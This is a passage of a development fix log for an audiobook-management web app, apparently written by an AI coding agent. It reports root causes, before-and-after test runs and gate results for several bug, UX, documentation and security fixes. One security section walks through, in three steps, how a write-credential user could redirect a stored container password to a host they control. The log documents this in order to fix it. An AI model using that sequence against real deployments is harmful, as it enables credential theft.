whose `panels()` helper had one line over 110 characters. Re-wrapping that line is the only change since.

After the fix, `tests.test_recheck_banner_reason tests.test_narrator_hold_advice tests.test_detail_panel`
gave `Ran 33 tests`, `OK`. The existing banner tests (`test_a_held_recheck_gets_the_edition_banner`,
`test_a_runtime_recheck_keeps_the_runtime_banner`, `test_a_recheck_says_still_a_different_narrator`)
pass unchanged.

**Gate** on `c789e8b`, run in an isolated `git archive` copy with
`python3 -I /opt/data/briefs/tools/wq_2026-12-25-ux-7_gate.py c789e8b`. The logs are in
`/opt/data/briefs/gates/wq-2026-12-25-ux-7-c789e8b/`.

```
gate for c789e8b (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-7-c789e8b/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5110 tests in 1162.867s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

`ruff check --statistics .` on `c789e8b` matches its parent `e179e45` exactly: `Found 1134 errors`,
1043 E501, 26 I001, 19 F401, 16 B905, 4 F541, and no `invalid-syntax`.

An earlier gate run on `f8b16ea` (the same fix before the test line was re-wrapped) was also green:
`Ran 5110 tests`, `OK`, `FAILURES: none`, and ruff `All checks passed!`. It counted 1044 E501 against the
parent's 1043, which caught the long line. That run was superseded, and the run above is the gate result
for this pass.

`python3 -m tests.matchbench` was not run: nothing in matching, tiering or unit selection changed.

### Needs decision (owner)

- **A failed re-check's banner stays on Overview.** The brief asks for the banner "on Match". For held
  and review books that is done. A failed book opens on Overview, and its recorded error is shown
  there, so the banner stays beside that error. Moving it, or opening failed books on Match, is your call.
- **Not fixed, same pattern on other statuses** (outside this finding's scope):
  - A re-checked *review* row always says "still not confident enough. ASIN … matches at <tier>". That
    includes a NONE match ("matches at NONE") and a damaged-files review.
  - A re-checked *failed* row that was an unmeasured refusal says "the conversion failed again", even
    though ffmpeg never started.
  - Both could be derived from `short_reason` the same way, if you want.

---

# FIXES — pass/wq-2026-12-28-web-2

## 2026-12-28-web-2 — HIGH BUG — A queued ASIN request can overwrite a newer edition choice or recreate a deleted book

Target `pass/wq-2026-12-28-web-2` in `/opt/data/wt-wq-2026-12-28-web-2`, base `bfb8561`, fix commit
`bdd94b1`. Source `review-2026-12-28-web-ecb5858.md`. The cited lines resolve at the base:
- `web.py:12336-12344` is `ManualQueue.admit()`. It appends the entry and calls `self._cond.notify_all()`.
- `state.py:1271-1278` is `set_asin_override`'s `INSERT INTO units ... ON CONFLICT(path) DO UPDATE`.

**Root cause.** For a queued **Use this ASIN**, the request handler called `MANUAL_QUEUE.admit()`, which
made the entry runnable at once. Only after that did it save the pin (audiobind-F01). This could happen:
1. A slot frees right then, and the drainer starts the action.
2. The worker writes the pin under the writer, the run finishes, and `CONTROL.dequeue` gives up the claim.
3. Another tab can now choose a different ASIN or delete the book, because the claim is gone.
4. The request thread resumes and runs `set_asin_override(rel, asin)` plus `lock_fields`. That restores
   the old pin, or the upsert inserts a new `review` row for the deleted book.

**What changed** (`audiobind/web.py`, `tests/test_manual_bounds.py`, `docs/known-issues.md`):
- `ManualQueue.admit(..., hold=False)`: with `hold=True`, a queued entry's `(rel, token)` goes into
  `self._held`. The drainer's wait condition is now `_head_runnable()`, which refuses to start a held
  head entry. The new `ready(rel, token)` releases the hold and calls `notify_all`. `reset()` and the
  `no_worker` path clear the hold too.
- The `set_asin` request passes `hold=True`. On `queued`, it saves the pin and the `asin` lock together
  inside `state.unit_writer(rel)`, then calls `MANUAL_QUEUE.ready(rel, token)` in a `finally`. If the
  save fails (for example `WriterBusy`), the entry still starts, and the worker saves the pin under the
  writer as before.
- So the write always lands while the book's `CONTROL` claim is still this request's. Delete and a second
  edition choice are refused until the action has run, and nothing is written after that.
- Retry, Convert anyway and Re-check write nothing from the request thread, so they are not held.
  The "run now" and "full" paths are unchanged.

**Test** (`ManualBoundsLive`, 2 new tests that use the `_late_queued_pin` helper):
- How the race is forced: the helper wraps `MANUAL_QUEUE.admit`. As soon as Two is queued, it frees the
  only slot. If Two then runs and gives up its claim before the handler returns (the race), the wrapper
  acts as the other tab right then. If not, it acts once Two has finished.
- `test_a_late_queued_pin_never_undoes_a_newer_choice`: the other tab pins `B0NEWER001`, and that pin must stay.
- `test_a_late_queued_pin_never_recreates_a_deleted_book`: the other tab deletes the row, and it must stay deleted.

Before the fix (test file only, `web.py` at base), `python3 -m unittest tests.test_manual_bounds -v` gave
`Ran 16 tests`, `FAILED (failures=2)`:
- `AssertionError: 'B005EHN61O' != 'B0NEWER001'`: the late write restored the old pin.
- `UnitState(path='Author/Two', status='review', ...) is not None`: the deleted book came back.

After the fix, `tests.test_manual_bounds tests.test_queue_depth tests.test_queue_hygiene` gave `Ran 97 tests`, `OK`.

**Gate** on `bdd94b1`, run in an isolated `git archive` copy with
`python3 -I /opt/data/briefs/tools/wq_2026-12-28-web-2_gate.py bdd94b1`. The logs are in
`/opt/data/briefs/gates/wq-2026-12-28-web-2-bdd94b1/`.

```
gate for bdd94b1 (isolated copy /opt/data/briefs/gates/wq-2026-12-28-web-2-bdd94b1/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5076 tests in 1184.031s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

`ruff check --statistics .` on `bdd94b1` matches base `bfb8561` exactly: `Found 1134 errors`, 1043 E501,
26 I001, 19 F401, 16 B905, 4 F541, and no `invalid-syntax`. No line added in this pass is over 110 characters.

An earlier gate run on `41bee3e` (the same fix before the docs note was amended in) was stopped about a
minute in, before it produced any result. No processes from it were left running. The run above is the
only gate result for this pass.

Not run: `tests.matchbench`, because no matching, tiering or unit selection changed. No version bump,
push, docker build or deploy.

### Needs decision (owner)

None. A note for the owner, which this pass does not change: if the request thread cannot take the
book's writer (`WriterBusy`, for example while a scan holds it), the chosen ASIN is saved only when the
queued action starts. That is the same as before audiobind-F01. A restart in that window still loses the
choice, and the log line "could not save the chosen ASIN" records it.

## 2026-12-28-web-1 — HIGH SECURITY — Resetting a secret can send container credentials to a different server

Target `pass/wq-2026-12-28-web-1` in `/opt/data/wt-wq-2026-12-28-web-1`, base `4059ee5`, fix commit
`7527e4c`. Source `review-2026-12-28-web-ecb5858.md`. The cited lines resolve at the base:
`web.py:11111` (`"/api/settings": "write"`), `web.py:15460` (`save_settings(self.state, {key: None for key
in reset_keys})`), `config.py:1222-1228` (`_binding_write`), `watcher.py:219-224` (`make_qbit`).

**Root cause.** In `config._binding_write`, every secret named in the write, including a reset
(`written[key] is None`), took `origin = new_origin`, the address saved at that moment. A reset restores the
container's value (`QBIT_PASS`), so a `write` credential could do this:
1. save `qbit_url=<its host>`, which withholds the stored password (2026-12-26-web-2);
2. reset `qbit_pass`, which restores `QBIT_PASS` and binds it to `<its host>`;
3. press Test, and `make_qbit()` logs in there with the container password.

The same rule covered `tracker_session`, `abs_token`, `deluge_pass`, `transmission_pass` and
`rtorrent_pass`. All of them go through `_SECRET_BINDINGS`.

**What changed** (`audiobind/config.py`, `tests/test_client_pass_binding.py`, `docs/known-issues.md`):
- In `_binding_write`, a reset binds the restored secret to the container's own address:
  `address(setting_env(url_key))`. `_bound_secret` then withholds it wherever the effective address
  differs. Moving the address back to the container's value, or resetting it too, sends it again.
- If the container sets no address for that secret, it is bound to `_NO_ADDRESS` (`"-"`). No address
  function returns that value, so the secret is withheld wherever an address is saved, until it is
  typed again.
- Typed, cleared, follow (setup-guide loopback) and address-only writes are unchanged.
- The `session_binding_write` docstring now states the reset rule. `docs/known-issues.md` has a new entry.
- `watcher.py` is unchanged. `make_qbit()` already reads the bound value from one snapshot.

**Test** (`TestAResetRestoresTheContainerSecretForTheContainerAddress`, 7 tests). Run against the base
`config.py` (fix stashed): `Ran 7 tests`, `FAILED (failures=5)`. These failed:
- the write-key move-then-reset (it posted `QBIT_PASS` to the attacker host);
- moving back to the container address after a reset;
- withholding when the container has no address;
- the tracker-session and ABS-token subtests.

With the fix, all 7 pass. The 9 binding/reset test modules together (`test_client_pass_binding`,
`test_session_origin_binding`, `test_abs_token_binding`, `test_saved_urls`, `test_reset_clears_backoff`,
`test_watcher_gui_settings`, `test_session_proof`, `test_wizard_step2`, `test_connection_row`) gave
`Ran 195 tests`, `OK`.

**Gate** on `7527e4c`, in an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-28-web-1_gate.py 7527e4c`). The logs are in
`/opt/data/briefs/gates/wq-2026-12-28-web-1-7527e4c/`.

```
gate for 7527e4c (isolated copy /opt/data/briefs/gates/wq-2026-12-28-web-1-7527e4c/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5074 tests in 1134.974s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Not run: `tests.matchbench`, because no matching, tiering or unit selection changed. No version bump,
push, docker build or deploy.

### Needs decision (owner)

1. **Reset when the container has no address.** The container sets the secret, e.g. `QBIT_PASS`, but
   not its address (`QBIT_URL` is empty) and the address is saved on the page. A reset then leaves the
   secret withheld until it is typed again. That is the safe reading of "withhold whenever the effective
   address differs". The other option is to treat the first saved address as the container's, which a
   write credential could choose. Owner: keep strict, or relax?
2. **Pre-existing, not changed here: a secret that was never bound goes to the first address saved.**
   Take a container secret with no container address and no binding yet. The first address saved
   (`_binding_write`'s "never bound" branch, `address(before url) or new_origin`) receives it, and a
   `write` credential can be the one saving it. That is the same problem as this finding, reached
   without a reset. Closing it would also change a fresh install where the owner sets only the password
   in the container and the URL on the page. Owner decision.

## 2026-12-25-ux-6 — MED UX — A tile's Save and test commits edits from other tabs

Target `pass/wq-2026-12-25-ux-6` in `/opt/data/wt-wq-2026-12-25-ux-6`, base `6d9dd46`, fix commit
`1d8f298`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's `web.py:3973-3987` had drifted. At the
base, the code it describes is `abWatchTest` (`web.py:8769-8805`, `abSaveSettings(fbId, true)` at 8782).
`docs/using.md:27-30` resolved unchanged.

**Root cause.** `abSaveSettings(fbId, quiet, only)` limits a save to the keys in `only`. A tile's own
**Save** (`abSaveTile`) passes them. Every "save, then test" caller passed none, so each saved every
changed field on the page, on every mounted tab, and every ticked **Clear** box:
- `abWatchTest('tracker')`: **Save and test tracker** (Watcher > 1 Tracker)
- `abWatchTest('qbit', 'ab-dc-test-fb')`: **Save and test** (Watcher > 3 Download client)
- `abWatchTest('hardcover', ...)`: Hardcover's **Save and test** (Library > Optional)
- `abIndexUpdate()`: **Update index now** (Library > Optional), the same save-first pattern

As a result, testing the download client could commit an unfinished bitrate on the Library tab and a
pending cookie Clear on 2 Session. The test's answer then replaced the save's feedback, including any
"unsaved changes remain" or clamp note. There was a second effect: the quiet save still set its 6 s
"clear the line" timer on the same feedback element, so a test that answered in under 6 s had its
answer erased. The base run below shows the line ending up `''`.

**What changed** (`audiobind/web.py`, `docs/using.md`):
- `abTileKeys(boxId, extra)` (OVERVIEW_SCRIPT) returns the `data-setting` keys inside one tile plus any
  extras named. `abSaveTile` now uses it, with the same behaviour.
- `AB_TEST_SCOPE` (WATCHER_SCRIPT) says what each test saves first:
  - tracker: the Tracker tile, plus `tracker_cookie_name` and `tracker_session`. The search sends
    them, both are in `WATCHER_REQUIRED`, and both live on the Session tile. Without them,
    `probe_tracker` answers "not set yet".
  - download client: its own tile only (`probe_qbit_report` reads only the client settings).
  - Hardcover: `hardcover_evidence` and `hardcover_token` only.
  - `abIndexUpdate` saves only `index_enabled`, `index_url` and `index_max_age_days`.
  - An unknown target saves nothing.
- Each button's hint now names what it saves:
  - tracker: "This tile's changes, and the session cookie name and value from the Session tile (the
    search sends them), are saved even if the test fails; changes on other tiles and tabs are not."
  - download client: "This tile's changes are saved even if the test fails; changes on other tiles
    and tabs are not."
  - Hardcover: "These two settings are saved even if the test fails; nothing else on the page is."
  - index: "Update index now saves these three settings first; nothing else on the page."
- The test's answer keeps the save's note in brackets, for example
  `Connected - qBittorrent v5.0 (saved - unsaved changes remain)`.
- `abSaveSettings` no longer sets the 6 s clear timer when `quiet`, because the caller writes its
  answer to that line. Only the two callers above pass `quiet`.
- `docs/using.md`, Settings tiles: says what each Save and test saves, that edits elsewhere stay
  unsaved, and that the answer keeps the save's note.
- Not touched: the setup guide's tests (`abWizardClientTest` / `abWizardTrackerTest`). They save
  through their own form (`abWizSave`), not the page's fields.

**Test** (new `tests/test_test_save_scope.py`, 7 tests, node harness, a fake DOM with one edit on every
tile and tab plus a ticked Clear on `tracker_session`):
- the download client test posts only `qbit_url`, and `clear` is empty;
- the tracker test posts the Tracker tile and the cookie name, and clears `tracker_session`;
- Hardcover posts its two settings only, and Update index now posts its index settings only;
- the answer keeps `(saved - unsaved changes remain)` and survives every pending timer;
- the tracker's extras equal `WATCHER_REQUIRED` minus the Tracker tile's own keys, and all of them are on
  the Session tile, so a new required field cannot drop out of the save without failing the test;
- every hint names what it saves.

`tests/test_settings_tiles.py`: one assertion pinned the old `abSaveTile` text. It now pins the new
call and the key collection.

Red before / green after. `/tmp/wq_2026-12-25-ux-6_before.py` runs the new file against a `git archive`
copy of the base `6d9dd46`. That copy gets inert `AB_TEST_SCOPE` / `abTileKeys` stubs, which the base's
`abWatchTest` / `abIndexUpdate` never call, so only the harness can load:

```
FAIL: test_download_client_test_saves_only_its_tile
AssertionError: {'settings': {'tracker_url': 'https://new.example', 'tra[279 chars]on']} != {'settings': {'qbit_url': 'http://b:8080'}, 'clear': []}
FAIL: test_each_scoped_button_names_what_it_saves
FAIL: test_hardcover_test_saves_only_its_two_settings
FAIL: test_the_answer_keeps_the_save_note_and_is_not_wiped
AssertionError: '' != 'Connected - qBittorrent v5.0 (saved - unsaved changes remain)'
FAIL: test_the_tracker_extras_are_the_required_settings_on_the_session_tile
FAIL: test_tracker_test_saves_its_tile_and_the_session_it_sends
FAIL: test_update_index_saves_only_the_enhanced_matching_settings
Ran 7 tests in 0.024s
FAILED (failures=7)
```

After the fix: `python3 -m unittest tests.test_test_save_scope tests.test_settings_tiles tests.test_audit_b
tests.test_watcher_tiles` → `Ran 61 tests in 1.344s` / `OK`. No added line is over 110 columns
(`git diff -U0 6d9dd46 | grep -cE '^\+.{111}'` → `0`). The match bench was not run because nothing in
matching, tiering or unit selection changed. There is no browser in this sandbox, so the proof is the
node harness, not a click-through.

**Gate** on `1d8f298`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-6_gate.py 1d8f298 6d9dd46`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-6-1d8f298/`:

```
gate for 1d8f298 (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-6-1d8f298/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5067 tests in 1138.114s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

`ruff check --statistics .` is identical on `1d8f298` and on the base `6d9dd46`: 1043 E501, 26 I001,
19 F401, 16 B905, 14 UP031, 4 F541, and 1134 in total on both. No new E501 and zero syntax findings.
An earlier gate run on the pre-amend sha `b2c0356` was stopped by hand before it finished, so it has
no result. That sha added 5 lines over 110 columns, which were wrapped before the amend.

**Needs decision**
- The tracker test saves the Session tile's cookie name and value along with its own tile, because
  the search cannot run without them, and the hint says so. If you would rather it never save outside
  its own tile, take the two keys out of `AB_TEST_SCOPE.tracker`. The test would then search with the
  *saved* session and fail "not set yet" until the Session tile is saved, and the hint would need to
  say that instead. The two keys are also in the test that guards them.
- Not saved by the tracker test: the allowed IP (`tracker_expected_egress_ip`, Optional). The egress
  guard reads the saved value, so an unsaved allowed-IP edit does not affect the test. This is
  unchanged from the base for the *saved* value, but the base would have saved a typed edit first.
- No version bump, tag, push, merge, docker build or deploy.

## 2026-12-25-ux-14 — MED RESPONSIVE — Discover's book dialog squeezes the title and action into 54 pixels

Target `pass/wq-2026-12-25-ux-14` in `/opt/data/wt-wq-2026-12-25-ux-14`, base `86584d7`, fix commit
`95b2c24`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's `web.py:1091-1107` resolves at the base
to the `.ab-bkm` / `.ab-bk-*` rules, unchanged.

**Root cause.** The book dialog (`#ab-disc-book`, `_disc_book_panel`) had no phone rules. Its header
`.ab-bk-head` is a row with `margin-right:64px`, kept clear for the absolutely placed **Close** on every line.
At 320 px: 320 − 40 (`.ab-bkm` padding) − 2 (border) − 48 (`.ab-bkm-box` padding) − 64 (margin) − 96 (cover)
− 16 (gap) = 54 px for the title, subtitle and action. The P8 phone rules only cover wishlist rows
(`.ab-disc-row[data-status]`), not this header. `.btn{white-space:nowrap}` stopped **Add to wishlist**
from wrapping, so it ran past its column.

**What changed** (`audiobind/web.py`, in the first `@media(max-width:640px)` block after the P8
wishlist rules, +7 lines, CSS only):
- `.ab-bk-head{flex-direction:column;gap:12px;margin-right:0}`: the cover keeps the top line, and the
  text goes under it at full width. **Close** only sits on that top line (top 14 px, about 30 px tall).
  There the 96 px cover leaves it room, so the 64 px margin is dropped on the lines below. The text
  column is now 230 px at 320 instead of 54.
- `.ab-bk-top{align-self:stretch}`: the text block fills the column.
- `.ab-bk-act .btn{max-width:100%;white-space:normal;height:auto;min-height:30px}`: the action can wrap
  inside the box instead of running past it. It stays the normal 30 px tall when it fits on one line.
- The desktop layout above 640 px is unchanged. The desktop `.ab-bk-head` still has `margin-right:64px`,
  and the test asserts this.

**Test** (`tests/test_audit_p8_ux.py`, new class `DiscoverBookDialogSurvivesPhoneWidths`, 3 tests):
- the phone block stacks the header, drops the Close margin and lets the action wrap, and the desktop
  rule is untouched;
- the arithmetic at 320 works out from the real stylesheet values to a 230 px text column, and cover
  plus Close fit on the top line;
- the panel's HTML puts the cover before `.ab-bk-top`, and the title, subtitle and Add to wishlist sit
  inside it, before the facts.

Red before / green after. `/tmp/ux14_wq-2026-12-25-ux-14_failbefore.py` runs the new class against a
`git archive` copy of the base (`86584d7`, before the commit) with the new test file:

```
FAIL: test_on_a_phone_the_text_goes_under_the_cover_with_no_close_margin (...)
AssertionError: no rule for .ab-bk-head
FAIL: test_the_text_column_is_the_whole_content_width_at_320 (...)
AssertionError: no rule for .ab-bk-head
Ran 3 tests in 0.003s
FAILED (failures=2)
```

The third test is a structure guard that passes on both. After the fix:
`python3 -m unittest tests.test_audit_p8_ux` → `Ran 61 tests in 0.689s` / `OK`.

No browser in this sandbox, so there is no screenshot or DOM measurement. The proof is the stylesheet
arithmetic above. No added line is over 110 columns (`git diff -U0 | grep -cE '^\+.{111}'` → `0`). The
match bench was not run because nothing in matching, tiering or unit selection changed.

**Gate** on `95b2c24`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-14_gate.py`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-14-95b2c24/`:

```
gate for 95b2c24 (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-14-95b2c24/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5060 tests in 1145.374s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**For the owner**
- No decision is needed. Before release, it is worth checking by eye at 320 and 390 px in a throwaway
  build (no browser here). In particular: the Close button beside the cover, a long title with a
  Knockoff badge, and the `Coming soon` button.
- Not changed, outside this finding: the loading and error lines in the empty dialog
  (`.ab-bkm-wait`, `.ab-bkm-err{margin:8px 40px 8px 0}`) also share the top line with Close. On phones
  the 40 px error margin is slightly less than Close's ~50 px reach into the content. Nothing was
  reported about it.
- No version bump, tag, push, merge, docker build or deploy.

## 2026-12-25-ux-13 — MED DOC — First-run instructions understate what Delete can remove on a read-only mount

Target `pass/wq-2026-12-25-ux-13` in `/opt/data/wt-wq-2026-12-25-ux-13`, base `ecb5858`, fix commit
`1a1322b`. Source `review-2026-12-25-ux-d9fa97c.md`. `web.py:12501-12506` from the brief is now
`_delete_source_confirmation()` / `_delete_output_confirmation()` (`web.py:12640-12700` at the base).
The UI was already right: on a read-only library it says `The source folder stays because the library
is read-only.` and separately lists the verified output files it will delete. So `web.py` is unchanged.

**Root cause.** The First run mount table in `docs/install.md:130` said `:ro rules out even Delete.`
A read-only `/library` only protects the source. Delete still permanently removes the converted copy
from `/output`, which is writable. `README.md:107-109` said Delete "removes the published output" but
did not say that the `/output` copy is outside what `:ro` protects.

**What changed**
- `docs/install.md` First run table, `/library` row: `Nothing to scan. :ro protects the source, but
  **Delete** can still permanently remove the converted copy from /output.`
- `README.md` Delete paragraph: `:ro protects only the source: Delete keeps the source folder untouched
  and tells you so, but it can still permanently remove the converted copy from the writable /output
  and forgets the book (the source folder will reappear on the next scan ...)`.
- Unchanged because they were already accurate: the Compose comment (`install.md:76`), the "Library
  mount: your call" paragraph (`install.md:98-101`, "it still removes the output"), and README line 25
  (that bullet is about source files only).

**Test** (`tests/test_onboarding_copy.py`, `TestDocs.test_a_read_only_library_does_not_protect_the_converted_copy`).
It checks that `rules out even Delete` is gone from install.md, that the `/library` table row has the
new sentence, and that the README states the new wording (whitespace-normalised).

Red before / green after. `/tmp/wq-2026-12-25-ux-13_prepost.py` runs the new test against the tree,
then with `INSTALL`/`README` swapped for `git show HEAD:` (the base docs, before the commit):

```
after (tree): OK
FAIL: test_a_read_only_library_does_not_protect_the_converted_copy (tests.test_onboarding_copy.TestDocs...)
AssertionError: 'rules out even Delete' unexpectedly found in '# Audiobind: installation and first run ...
Ran 1 test in 0.001s
FAILED (failures=1)
before (HEAD docs): FAIL
```

**Gate** on `1a1322b`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-13_gate.py`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-13-1a1322b/`:

```
gate for 1a1322b (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-13-1a1322b/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5057 tests in 1197.950s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The longest added Python line is 103 columns (limit 110, checked over `git show HEAD -- tests/`). The
match bench was not run because nothing in matching, tiering or unit selection changed.

**Left for the owner / Needs decision.**
- Nothing needs a decision. `templates/audiobind.xml` (a hard stop, read only) already says it
  correctly. The Library path description ends `this disables source-delete (Delete then removes only
  the output).` No template change is needed.
- No version bump, tag, push, merge, docker build, restart or live config write was done. Not checked
  in a browser: the sandbox has no browser, and verify-page rendered the UI.


## 2026-12-25-ux-12 — MED COPY — The session test can claim a tracker error proves sign-in is fine

Target `pass/wq-2026-12-25-ux-12` in `/opt/data/wt-wq-2026-12-25-ux-12`, base `352d5c2`, fix commit
`3ac882e`. Source `review-2026-12-25-ux-d9fa97c.md`. `wizard.py:409-427` from the brief is
`_settings_failure()` (`wizard.py:412-430` at the base). `web.py:15565-15579` was the review base's
`target == "session"` branch of the watcher-test route. It only validates the typed value and calls
`wizard.test_tracker(..., settings_page=True)`. The page's `abTestSession()` shows `message` as it
comes. Neither builds the wording, so `web.py` is unchanged.

**Root cause.** On the Settings page, every `TrackerError` that was not a `TrackerAuthError` and was
not status 200 ended `The tracker did not answer: <why>. This is not a sign-in problem.` That covered
a connection failure (status 0), HTTP 429, 5xx and any other status, including a 401/403 that
`auth_rejection()` did not recognise. In none of these cases did Audiobind read an answer about the
cookie, so the sentence gave a verdict on a session that was never verified. The generic
`except Exception` path reused the same sentence.

**What changed** (`audiobind/wizard.py`)
- `_settings_failure(exc, status, proxy=False, wait=0.0)`. Every non-auth failure now says what
  happened, adds `so the session could not be checked`, and gives the step before pressing Test
  again:
  - no answer: `Audiobind could not reach your tracker, so the session could not be checked. Check
    the tracker address and this container's internet connection, then press Test again.` With a
    tracker proxy it says `... through your tracker proxy ... Check that the tracker proxy is running`.
  - 429: `Your tracker asked Audiobind to slow down (HTTP 429), so the session could not be checked.
    Press Test again in a few minutes.`
  - 5xx: `Your tracker had a problem of its own (HTTP 503), so the session could not be checked.
    Press Test again in a few minutes.`
  - 404: names the search path. An unexplained 401/403 says the tracker turned the request away
    without saying the session was rejected, and names the address/cookie. Any other status names
    the search settings.
  - a non-tracker exception: `The Test stopped before Audiobind could read an answer from your
    tracker, so the session could not be checked. Press Test again in a minute.`
- A Test of the saved cookie runs on the watcher's shared client. Its backoff blocks the next Test,
  so 429/5xx/other give that real time (`Press Test again in 42 seconds.`). A typed cookie runs on a
  one-off client whose backoff does not carry over, so it gets the fixed wording (`wait=0`).
- Unchanged: the session-rejected sentence (`TrackerAuthError`), the status-200 sentence, the step 4
  wizard wording (`_tracker_failure`), and the appended `That cookie is not the one saved ...`.
- `docs/using.md` (Session cookie paragraph) describes the new answer.

**Tests** (`tests/test_web_tracker_test.py`). `TimedOut` and `ServerError` now assert the exact new
sentences, and that `sign-in problem` is absent. New tests: the proxy step; a saved-cookie 503 that
names the backoff time; `SlowDown` (429, one request, never retried); and `NoVerdictWording`. That
class checks eight status/proxy/exception cases directly, plus the backoff time.

Red before the fix (the fix commit's tests run with `audiobind/wizard.py` at the base, set aside
with a tagged stash):

```
ERROR: test_a_backoff_in_force_is_the_retry_time (...NoVerdictWording...)
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=0, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=0, proxy=True, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=429, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=503, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=404, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=403, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=400, proxy=False, exc=TrackerError('x'))
ERROR: test_every_non_auth_failure (...NoVerdictWording...) (status=0, proxy=False, exc=None)
FAIL: test_5xx_says_the_session_could_not_be_checked (...ServerError...)
FAIL: test_the_saved_cookie_names_the_backoff_the_next_test_meets (...ServerError...)
FAIL: test_429_says_the_session_could_not_be_checked (...SlowDown...)
FAIL: test_the_session_could_not_be_checked (...TimedOut...)
FAIL: test_through_the_proxy_the_step_is_the_proxy (...TimedOut...)
Ran 24 tests in 14.105s
FAILED (failures=5, errors=9)
```

Green after: `python3 -m unittest tests.test_web_tracker_test` gives `Ran 24 tests in 14.124s` / `OK`.

**Gate** on `3ac882e`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-12_gate.py`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-12-3ac882e/`:

```
gate for 3ac882e (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-12-3ac882e/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5056 tests in 1135.858s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

No added Python line is over 110 columns (checked over `git diff -U0`). The match bench was not run:
nothing in matching, tiering or unit selection changed.

**Left for the owner / Needs decision.**
- Not changed, outside this finding: a status-200 failure on the Settings page still reads `The
  session may have expired, or the search settings are wrong.` That includes `TrackerQueryRefused`,
  which the client raises only after it has noted the session as good. The sentence hedges, so it
  makes no false claim, but it could say the session works. Your call whether to word it apart.
- No version bump, tag, push, merge, docker build, restart or live config write was done. Not checked
  live: the Test against a real tracker (the sandbox has no tracker or browser). The wording is
  covered by the fake-transport tests above.


## 2026-12-25-ux-11 — MED UX — A full credit window gives no time for the next available download

Target `pass/wq-2026-12-25-ux-11` in `/opt/data/wt-wq-2026-12-25-ux-11`, base `1299f6a`, fix commit
`3fa7622`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's lines had drifted at the base: the
wishlist sentence is `_wedge_sentence()` at `web.py:7268-7278`, the cycle label at `:7298`, and the
rolling window is `time.time() - 86400` in `Watcher._budget()` (`watcher.py:1461`) and
`Watcher.wedge_status()` (`:2005`). `Budget.may_spend()` is at `watcher.py:1025-1037`.

**Root cause.** The ledger counts credits spent in a rolling 24 hours, but the bar said "N left of
today's allowance", which suggests a midnight reset. Nothing said when the oldest spend would leave
the window. The "left" count was `per_day - spent` and ignored the reserve. With cap 3, reserve 1 and
2 spent, the bar said "1 left of today's allowance, 1 kept in reserve" while `may_spend()` refused.
A reserve at or above the cap blocks every spend. Only the Settings hint said so; the bar and the
book notes did not.

**What changed**
- `state.py`: `wedge_spend_times_since(when)` returns the `spent_at` of each `credit_spends` row
  `wedges_spent_since(when)` counts, oldest first.
- `watcher.py`: `CREDIT_WINDOW_S = 86400`. `credit_cap()` is the per-day cap minus the reserve
  (None = no cap, 0 = the reserve takes it all). `next_credit_at(spends, cap, now)` is when enough
  of the oldest spends turn 24 hours old for one more credit, or None.
  `Budget` carries the window's spend times (`_budget()` reads them once, `spent_day = len(spends)`).
  A spend made this cycle is appended too, so a later row in the same cycle gets the right time.
  `may_spend()` wording:
  - per-day cap: `2 freeleech credits spent in the last 24 hours, the cap for any rolling 24 hours;
    the next can be spent after 2026-12-29 09:14`
